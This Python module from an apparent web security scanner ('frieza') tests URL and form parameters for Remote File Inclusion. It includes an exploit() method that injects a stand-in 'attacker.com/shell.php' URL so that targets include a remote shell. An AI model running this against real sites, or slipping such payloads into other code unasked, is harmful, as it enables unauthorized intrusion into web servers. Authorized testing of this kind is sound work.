# ============================================================================
# FILE: frieza/modules/rfi.py - FULLY FLESHED OUT
# ============================================================================
import requests
import urllib3
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from frieza.config.config import Config
from frieza.core.utils import save_results_json

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class RFI:
    """
    Advanced Remote File Inclusion detection module.
    Tests for ability to include remote files and provides exploitation capabilities.
    """
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Test remote URLs (safe test servers)
        self.test_urls = [
            "http://example.com/test.txt",
            "https://raw.githubusercontent.com/test/test.txt",
            "http://www.example.com/shell.php",
        ]
    
    def check(self):
        """
        Quick check if potentially vulnerable to RFI.
        
        Returns:
            bool: True if potentially vulnerable
        """
        self.print_func("⚠️ Warning: RFI testing is for authorized use only. Ensure you have permission.", 'red')
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        
        results = {'vulnerable': False, 'details': []}
        
        # Try with common RFI parameters (GET)
        test_params = ['page', 'file', 'include', 'url', 'path']
        for param in test_params:
            for test_url in self.test_urls[:1]:  # Test with first URL
                test_endpoint = f"{self.url}?{param}={test_url}"
                if self._test_single_payload(test_endpoint, test_url, method='GET'):
                    results['vulnerable'] = True
                    results['details'].append({'param': param, 'url': test_url, 'method': 'GET'})
                    return True
        
        # Test existing parameters (GET)
        if params:
            for param_name in params.keys():
                if self._test_parameter(param_name, method='GET'):
                    results['vulnerable'] = True
                    results['details'].append({'param': param_name, 'url': self.test_urls[0], 'method': 'GET'})
                    return True
        
        # Test POST requests
        for param in test_params:
            for test_url in self.test_urls[:1]:
                if self._test_single_payload(self.url, test_url, method='POST', param=param):
                    results['vulnerable'] = True
                    results['details'].append({'param': param, 'url': test_url, 'method': 'POST'})
                    return True
        
        # Save results
        filepath = save_results_json(results, output_dir=Config.OUTPUT_DIR)
        self.print_func(f"RFI check results saved to {filepath}", 'green')
        return False
    
    def _test_parameter(self, param_name, method='GET'):
        """Test a specific parameter for RFI."""
        for test_url in self.test_urls:
            modified_url = self._modify_parameter(param_name, test_url) if method == 'GET' else self.url
            if self._test_single_payload(modified_url, test_url, method=method, param=param_name):
                return True
        return False
    
    def _test_single_payload(self, test_endpoint, remote_url, method='GET', param=None):
        """Test a single URL/payload combination."""
        try:
            if method == 'GET':
                response = self.session.get(test_endpoint, timeout=Config.SCAN_TIMEOUT, verify=Config.VERIFY_SSL)
            else:  # POST
                data = {param: remote_url} if param else {}
                response = self.session.post(test_endpoint, data=data, timeout=Config.SCAN_TIMEOUT, verify=Config.VERIFY_SSL)
            
            # Check if remote URL domain appears in response
            remote_domain = urlparse(remote_url).netloc
            if remote_domain in response.text:
                return True
            
            # Check for common RFI indicators
            rfi_indicators = ['example.com', 'phpinfo', 'test content']
            for indicator in rfi_indicators:
                if indicator in response.text.lower():
                    return True
            
        except Exception as e:
            self.print_func(f"Error in RFI test: {str(e)}", 'red')
            return False
    
    def _modify_parameter(self, param_name, payload):
        """Modify a specific parameter with a payload."""
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        
        if param_name in params:
            params[param_name] = [payload]
        else:
            params[param_name] = [payload]
        
        new_query = urlencode(params, doseq=True)
        return urlunparse((
            parsed.scheme,
            parsed.netloc,
            parsed.path,
            parsed.params,
            new_query,
            parsed.fragment
        ))
    
    def exploit(self, attacker_url="http://attacker.com/shell.php"):
        """
        Attempt to exploit RFI by including a malicious file.
        
        Args:
            attacker_url: URL of the malicious file to include
        
        Returns:
            dict: Exploitation results
        """
        self.print_func("⚠️ Warning: RFI exploitation is highly sensitive. Use only on authorized targets.", 'red')
        results = {'success': False, 'details': []}
        
        # Test parameters for exploitation
        test_params = ['page', 'file', 'include', 'url', 'path']
        for param in test_params:
            # Try GET
            test_endpoint = f"{self.url}?{param}={attacker_url}"
            if self._test_single_payload(test_endpoint, attacker_url, method='GET'):
                results['success'] = True
                results['details'].append({
                    'param': param,
                    'url': attacker_url,
                    'method': 'GET',
                    'message': 'Successfully included remote file'
                })
                break
            
            # Try POST
            if self._test_single_payload(self.url, attacker_url, method='POST', param=param):
                results['success'] = True
                results['details'].append({
                    'param': param,
                    'url': attacker_url,
                    'method': 'POST',
                    'message': 'Successfully included remote file'
                })
                break
        
        # Save results
        filepath = save_results_json(results, output_dir=Config.OUTPUT_DIR)
        self.print_func(f"Exploitation results saved to {filepath}", 'green')
        return results